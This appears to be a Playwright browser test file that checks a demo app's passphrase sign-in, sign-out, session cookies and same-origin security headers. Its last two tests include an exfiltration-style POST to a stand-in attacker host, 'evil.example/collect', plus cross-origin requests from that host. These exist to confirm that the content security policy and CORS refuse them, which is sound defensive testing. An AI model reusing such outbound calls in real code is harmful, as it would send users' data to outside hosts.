import { createServer } from "node:http";
import type { APIRequestContext, BrowserContext, Page } from "@playwright/test";
import { loginWords } from "../../src/data/words/login";
import { FAKE_API } from "../../playwright.auth";
import { expect, test, towerCount, worldReady } from "../support/fixtures";

/**
 * Sign-in, sign-out and one origin (S901-AC1, S901-AC3, S901-AC6, S901-AC9), in the browser, on the gated demo stack.
 * Runs in CI only: it needs the server and its database.
 *
 * Each test runs in a fresh context with no stored session; several sign in first. The shared signed-in state the `stack`
 * project saved (AUTH_FILE) is never used here and never ended: the tests below end only sessions they made.
 * Login limits: the CI server allows 50 tries per caller; this file makes under 15 tries, right and wrong, per run.
 *
 * Nothing is recorded here. The journeys and phone projects keep a trace and a screenshot of a failing test, and this file
 * types the real passphrase (the login request body, the typed value), so a failure could put it in the uploaded report.
 * Recording is off for this file, and every place that types or sends the passphrase turns a failure into a message without it.
 */

test.use({ storageState: { cookies: [], origins: [] }, trace: "off", video: "off", screenshot: "off" });
test.skip(FAKE_API, "MM_FAKE_API=1 has no login to test");

const COOKIE = "__Host-mm_session";
const PASSPHRASE = process.env.TEST_OWNER_PASSPHRASE ?? "";
const NOT_THE_PASSPHRASE = "not the passphrase";

/**
 * A browser prints a console error for a fetch the server answered with 401. That is the expected answer here, so the
 * line is removed from this test's list, by pattern, with the reason. The global guard in fixtures.ts stays as it is.
 */
function expectConsoleLine(problems: string[], pattern: RegExp, why: string): void {
  void why; // read by the next person: the reason for removing this one line
  for (let i = problems.length - 1; i >= 0; i--) if (pattern.test(problems[i])) problems.splice(i, 1);
}
const REFUSED_401 = /Failed to load resource: the server responded with a status of 401/;

const field = (page: Page) => page.getByLabel(loginWords.label);
const submitButton = (page: Page) => page.getByRole("button", { name: loginWords.submit });
const isLogin = (r: { url(): string; request(): { method(): string } }) => r.url().endsWith("/api/auth/login") && r.request().method() === "POST";
/**
 * Type the real passphrase and press Open (a click or a double tap). Two ways a failure could leak the value, both closed:
 * Playwright's error for a failed fill prints the value in its call log, so that error is rethrown without it; and a failed
 * check stores an ARIA snapshot of the page that includes every field's value (error-context.md, uploaded with the report),
 * so the field is emptied the moment Open is pressed, before any later check can fail. The app has already read the value
 * by then: the submit handler runs during the click.
 */
async function typeAndOpen(page: Page, press: "click" | "dblclick" = "click"): Promise<void> {
  try {
    try {
      await field(page).fill(PASSPHRASE);
    } catch {
      throw new Error("could not type into the passphrase field (the typed value is left out on purpose)");
    }
    await submitButton(page)[press]();
  } finally {
    await page
      .evaluate(() => document.querySelectorAll<HTMLInputElement>("input[type=password]").forEach((i) => (i.value = "")))
      .catch(() => undefined); // the page may already have moved on to the world: nothing left to empty
  }
}
/** Press Open and wait for the login request's answer; returns its status. */
async function submitAndWait(page: Page): Promise<number> {
  const [response] = await Promise.all([page.waitForResponse(isLogin), submitButton(page).click()]);
  return response.status();
}
const failedLine = (page: Page) => page.getByRole("alert").filter({ hasText: loginWords.failed });
/** The world is open: the sign-out button is there, the passphrase field is not. */
async function expectWorld(page: Page) {
  await expect(page.getByRole("button", { name: loginWords.signOut })).toBeVisible();
  await expect(field(page)).toHaveCount(0);
}
async function sessionCookies(context: BrowserContext) {
  return (await context.cookies()).filter((c) => c.name === COOKIE);
}
async function signInByCode(context: BrowserContext) {
  expect(PASSPHRASE.length > 0, "TEST_OWNER_PASSPHRASE is set").toBe(true);
  let status: number;
  try {
    status = (await context.request.post("/api/auth/login", { data: { passphrase: PASSPHRASE } })).status();
  } catch {
    throw new Error("the sign-in request failed (its body is left out on purpose)");
  }
  expect(status, "sign-in status").toBe(204);
}
/** A second client holding a copy of the browser's cookies: it can end the server's session without touching the browser. */
async function otherClient(context: BrowserContext, baseURL: string, newContext: (o: object) => Promise<APIRequestContext>) {
  return newContext({ baseURL, storageState: { cookies: await context.cookies(), origins: [] } });
}

test("S901-AC1: a wrong or empty passphrase shows the one line and sets no cookie", async ({ page, context, problems }) => {
  await page.goto("/");
  await field(page).fill(NOT_THE_PASSPHRASE);
  expect(await submitAndWait(page), "a wrong passphrase is answered 401").toBe(401);
  await expect(failedLine(page)).toBeVisible();
  expect(await sessionCookies(context), "no cookie after a wrong passphrase").toEqual([]);

  // A fresh load, so the line from the wrong try is gone and the empty try must show its own.
  await page.reload();
  await expect(failedLine(page)).toHaveCount(0);
  await expect(field(page)).toHaveValue("");
  expect(await submitAndWait(page), "an empty passphrase is sent and answered 401").toBe(401);
  await expect(failedLine(page)).toBeVisible();
  expect(await sessionCookies(context), "no cookie after an empty passphrase").toEqual([]);
  await expect(field(page)).toBeVisible();
  expectConsoleLine(problems, REFUSED_401, "a refused sign-in is a 401, which the browser also prints as a console error");
});

test("S901-AC1: the right passphrase opens the world with an HttpOnly, Secure, Strict cookie @phone", async ({ page, context }) => {
  expect(PASSPHRASE.length > 0, "TEST_OWNER_PASSPHRASE is set").toBe(true);
  await page.goto("/");
  await typeAndOpen(page);
  await expectWorld(page);
  expect(new URL(page.url()).pathname).toBe("/");
  const cookies = await sessionCookies(context);
  expect(cookies).toHaveLength(1);
  expect(cookies[0]).toMatchObject({ httpOnly: true, secure: true, sameSite: "Strict" });
  expect((await page.request.get("/api/auth/me")).status(), "the next world request gets data").toBe(204);
});

test("S901-AC1: a double tap sends one login request", async ({ page }) => {
  expect(PASSPHRASE.length > 0, "TEST_OWNER_PASSPHRASE is set").toBe(true);
  let sent = 0;
  page.on("request", (r) => {
    if (r.url().endsWith("/api/auth/login") && r.method() === "POST") sent += 1;
  });
  // Hold the answer so the second tap lands while the first is still in flight.
  await page.route("**/api/auth/login", async (route) => {
    await new Promise((done) => setTimeout(done, 600));
    await route.continue();
  });
  await page.goto("/");
  await typeAndOpen(page, "dblclick");
  await expectWorld(page);
  expect(sent, "login requests sent for a double tap").toBe(1);
});

test("S901-AC1: Enter twice sends one login request", async ({ page, problems }) => {
  let sent = 0;
  page.on("request", (r) => {
    if (r.url().endsWith("/api/auth/login") && r.method() === "POST") sent += 1;
  });
  await page.route("**/api/auth/login", async (route) => {
    await new Promise((done) => setTimeout(done, 600));
    await route.continue();
  });
  await page.goto("/");
  await field(page).fill(NOT_THE_PASSPHRASE);
  await field(page).press("Enter");
  await field(page).press("Enter");
  await expect(failedLine(page)).toBeVisible();
  expect(sent, "login requests sent for two Enter presses").toBe(1);
  expectConsoleLine(problems, REFUSED_401, "a refused sign-in is a 401, which the browser also prints as a console error");
});

test("S901-AC1: with no connection the same line shows and there is no cookie", async ({ page, context }) => {
  await page.goto("/");
  await field(page).fill(NOT_THE_PASSPHRASE);
  await context.setOffline(true);
  await page.getByRole("button", { name: loginWords.submit }).click();
  await expect(failedLine(page)).toBeVisible();
  await context.setOffline(false);
  expect(await sessionCookies(context), "no cookie when the server cannot be reached").toEqual([]);
  await expect(field(page)).toBeVisible();
  // The browser's "net::ERR_INTERNET_DISCONNECTED" line is already known noise in fixtures.ts.
});

test("S901-AC3: signed out on a phone, any page is the login screen and nothing else @phone", async ({ page, problems }) => {
  await page.setViewportSize({ width: 390, height: 844 });
  const apiCalls: string[] = [];
  page.on("request", (r) => {
    if (new URL(r.url()).pathname.startsWith("/api/")) apiCalls.push(`${r.method()} ${new URL(r.url()).pathname}`);
  });
  const sideways = () => page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
  // The server answers every page request (Accept: text/html) outside /api with the login screen; /api paths get JSON 401.
  for (const path of ["/", "/anything-at-all", "/places/anything"]) {
    const response = await page.goto(path);
    expect(response?.status(), `${path} answers the login screen`).toBe(200);
    await expect(page.getByRole("heading", { name: loginWords.title })).toBeVisible();
    await expect(field(page), "the field is labelled").toBeVisible();
    await expect(field(page)).toHaveAttribute("type", "password");
    await expect(field(page)).toHaveAttribute("autocomplete", "current-password");
    const username = page.locator('input[name="username"]');
    await expect(username, "the hidden username a password manager pairs with").toHaveCount(1);
    await expect(username).toBeHidden();
    await expect(username).toHaveAttribute("autocomplete", "username");
    await expect(page.getByRole("alert"), "one announcer for errors").toHaveCount(1);
    await expect(page.getByRole("button", { name: loginWords.signOut })).toHaveCount(0);
    const world = await page.evaluate(() => (window as unknown as { __mm?: unknown }).__mm);
    expect(world, "no world on the login screen").toBeUndefined();
    // Nothing but the login words: no holding, no price, no number at all.
    const text = (await page.locator("body").innerText()).replace(/\s+/g, " ").trim();
    expect(text, `${path}: the page says only the login words`).toBe(`${loginWords.title} ${loginWords.label} ${loginWords.submit}`);
    expect(await sideways(), `${path}: no sideways scrolling`).toBeLessThanOrEqual(0);
  }

  // With the one line showing, the screen still fits and there is still one alert.
  await field(page).fill(NOT_THE_PASSPHRASE);
  expect(await submitAndWait(page)).toBe(401);
  await expect(failedLine(page)).toBeVisible();
  await expect(page.getByRole("alert"), "exactly one alert with the line showing").toHaveCount(1);
  expect(await sideways(), "no sideways scrolling with the line showing").toBeLessThanOrEqual(0);
  expectConsoleLine(problems, REFUSED_401, "a refused sign-in is a 401, which the browser also prints as a console error");

  expect(apiCalls.filter((c) => c !== "POST /api/auth/login"), "the login screen asks the server for nothing before sign-in").toEqual([]);
});

test("S901-AC6: a session ended on the server shows the login screen mid-use, and signing in reopens the world", async ({
  page,
  context,
  baseURL,
  playwright,
}) => {
  await signInByCode(context);
  await page.goto("/");
  await expectWorld(page);
  // The yard asks for the world once (S302-T3). Let that answer land first, so it cannot race the session ending below:
  // a late 401 there reloads the page on its own and writes a console error the guard rejects.
  await worldReady(page);
  await expect.poll(() => towerCount(page), { message: "the world answer has arrived" }).not.toBeNull();

  // End the session from a second client: the browser keeps its cookie, so only the server's side has ended.
  const other = await otherClient(context, baseURL ?? "", (o) => playwright.request.newContext(o));
  expect((await other.post("/api/auth/logout")).status(), "sign-out status").toBe(204);
  await other.dispose();
  expect(await sessionCookies(context), "the browser still holds the old cookie").toHaveLength(1);

  expect((await page.request.get("/api/auth/me")).status(), "the next world request is refused").toBe(401);
  // The yard asks for the world only when it opens, so the next request the page makes is this reload. The 30-day and
  // 7-day expiry rules are covered by the API tests with a fake clock, not here.
  await page.reload();
  await expect(field(page)).toBeVisible();
  await expect(page.getByRole("button", { name: loginWords.signOut })).toHaveCount(0);

  await typeAndOpen(page);
  await expectWorld(page);
  expect((await page.request.get("/api/auth/me")).status(), "signing in again reopens the world").toBe(204);
});

test("S901-AC6: the Sign out button ends the server session, not only the cookie @phone", async ({ page, context, baseURL, playwright }) => {
  await signInByCode(context);
  const answered = page.waitForResponse("**/api/world");
  await page.goto("/");
  await expectWorld(page);
  await answered; // else the page's own request can land after the sign-out and log a 401
  const copy = await otherClient(context, baseURL ?? "", (o) => playwright.request.newContext(o));

  await page.getByRole("button", { name: loginWords.signOut }).click();
  await expect(field(page)).toBeVisible();
  await expect(page.getByRole("button", { name: loginWords.signOut })).toHaveCount(0);
  expect((await page.request.get("/api/auth/me")).status(), "signed out").toBe(401);
  expect((await copy.get("/api/auth/me")).status(), "the old cookie no longer works").toBe(401);
  await copy.dispose();
});

test("S901-AC9: another origin's page cannot read the API, and the app cannot call another origin", async ({ page, context, problems }) => {
  await signInByCode(context);
  await page.goto("/");
  await expectWorld(page);

  // The other site is reachable on purpose and says "yes, anyone may read me": Access-Control-Allow-Origin: *. So the only
  // thing that can stop the app calling it is the app's own policy (connect-src 'self'), not a missing host name.
  const evilHits: string[] = [];
  await context.route("https://evil.example/**", (route) => {
    evilHits.push(`${route.request().method()} ${new URL(route.request().url()).pathname}`);
    return route.fulfill({
      status: 200,
      headers: { "access-control-allow-origin": "*", "content-type": "text/html" },
      body: "<!doctype html><title>x</title>",
    });
  });

  // 1. A page on another origin, in the same browser as the signed-in owner, asks for the owner's session check. The other
  // origin is a small real server on another port of this machine, not evil.example and not a Playwright-made page: Chrome
  // refuses a call from a page it takes to be public to a loopback address ("local network access") before it leaves the
  // browser, which would prove nothing about the server. Another port is the same site, so the browser sends the owner's
  // cookie and the server answers: only the missing CORS grant is left to keep the page from reading it.
  const other = createServer((_req, res) => {
    res.writeHead(200, { "content-type": "text/html" });
    res.end("<!doctype html><title>x</title>");
  });
  await new Promise<void>((done) => other.listen(0, "127.0.0.1", done));
  try {
    const port = (other.address() as { port: number }).port;
    const evil = await context.newPage();
    await evil.goto(`http://localhost:${port}/`);
    const url = new URL("/api/auth/me", page.url()).toString();
    // Playwright's own response event does not fire for an answer the browser kept from the page, so read the network
    // answers from the browser's debugging channel: what the server sent, whatever the page was allowed to see.
    const answers: { status: number; allowOrigin: string | undefined }[] = [];
    const wanted = new Map<string, string>();
    const cdp = await context.newCDPSession(evil);
    await cdp.send("Network.enable");
    cdp.on("Network.requestWillBeSent", (e) => wanted.set(e.requestId, e.request.url));
    cdp.on("Network.responseReceivedExtraInfo", (e) => {
      if (wanted.get(e.requestId) !== url) return;
      const names = Object.keys(e.headers).filter((h) => h.toLowerCase() === "access-control-allow-origin");
      answers.push({ status: e.statusCode, allowOrigin: names.length ? e.headers[names[0]] : undefined });
    });
    const outcome = await evil.evaluate(async (target) => {
      try {
        const res = await fetch(target, { credentials: "include" });
        return `read: ${res.status}`;
      } catch (e) {
        return e instanceof TypeError ? "refused" : "other error";
      }
    }, url);
    // The request reached the server and it answered, but with no Access-Control-Allow-Origin, so the browser kept the answer from the page.
    await expect.poll(() => answers.length, "the call reached the server").toBeGreaterThan(0);
    expect(answers.map((a) => a.status), "the server answered the owner's cookie").toEqual(answers.map(() => 204));
    expect(answers.map((a) => a.allowOrigin), "the server granted no origin").toEqual(answers.map(() => undefined));
    expect(outcome, "the page's script was refused the answer").toBe("refused");

    await evil.close();
  } finally {
    await new Promise((done) => other.close(done));
  }

  // 2. The app's own page may not connect anywhere else (connect-src 'self').
  const hitsBefore = evilHits.length;
  const blocked = await page.evaluate(async () => {
    try {
      await fetch("https://evil.example/collect", { method: "POST", body: "x" });
      return "sent";
    } catch {
      return "refused";
    }
  });
  expect(blocked, "the app cannot call another origin").toBe("refused");
  expect(evilHits.slice(hitsBefore), "the other origin was never reached").toEqual([]);
  expectConsoleLine(
    problems,
    /evil\.example\/collect.*(Content Security Policy|blocked)/,
    "the two lines the browser prints for the call the policy refused; that refusal is the thing under test",
  );
});

test("S901-AC9: no answer grants another origin access, and every answer carries the safe headers", async ({ request }) => {
  const evilOrigin = "https://evil.example";
  for (const [method, path] of [
    ["GET", "/api/auth/me"],
    ["POST", "/api/auth/logout"],
    ["POST", "/api/auth/login"],
    ["OPTIONS", "/api/auth/login"],
    ["GET", "/"],
  ] as const) {
    const res = await request.fetch(path, {
      method,
      headers: { Origin: evilOrigin, "Access-Control-Request-Method": "POST", "Content-Type": "application/json" },
      data: method === "POST" ? { passphrase: NOT_THE_PASSPHRASE } : undefined,
    });
    const headers = res.headers();
    expect(Object.keys(headers).filter((h) => h.startsWith("access-control-")), `${method} ${path}: no Access-Control-* header`).toEqual([]);
    // "/" is the login screen (200) when signed out; every other answer here is a refusal.
    if (path !== "/") expect(res.status(), `${method} ${path}: nothing for another origin`).toBeGreaterThanOrEqual(400);
    expect(headers["content-security-policy"], `${method} ${path}`).toContain("connect-src 'self'");
    expect(headers["x-content-type-options"], `${method} ${path}`).toBe("nosniff");
    expect(headers["referrer-policy"], `${method} ${path}`).toBe("no-referrer");
  }
});
